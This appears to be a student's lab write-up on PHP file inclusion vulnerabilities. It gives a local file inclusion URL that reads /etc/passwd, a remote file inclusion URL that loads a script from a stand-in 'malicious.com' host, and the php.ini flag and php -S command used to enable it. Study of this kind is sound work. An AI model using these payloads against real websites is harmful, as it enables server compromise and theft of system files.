
Deliverable 5.  Create a technical article on php server usage as illustrated in this lab.  We will make use of this functionality for several targets in Middle earth.  Provide a link to this article.

# File Inclusion Vulnerabilities
There are two kinds of FIVs, the first being Local File Include. This is where you feed a PHP url something like the following:
```
http://mywebsite.com/index.php?page=../../../etc/passwd
```
And in this above example, I fed a file that shouldn't be accessible to the server and got back that file on the web page.

## Remote File Inclusion
Remote file inclusion is a little bit different, as it instead feeds the above URL with another URL to a malicious PHP script that is located elsewhere like another website. It would look something like this:
```
http://mywebsite.com/index.php?page=http://malicious.com/exploit.php
```
However, for this to work, the PHP.ini setting on the server must have the following flag set to true:
```
allow_url_include = On
```
So if someone were to change that INI file on a website, by say copying /etc/php/8.1/cli/php.ini, changing the flag in the copy, and then replacing the INI on the website, it could be possible to have a remote exploit set up.

### Commands Used
```
php -S [local IP]:[port #] -c php.ini
```
The above here let me host my own localhosted php webserver that used a different local php.ini file that I had set up with the allow_url_include flag on.

```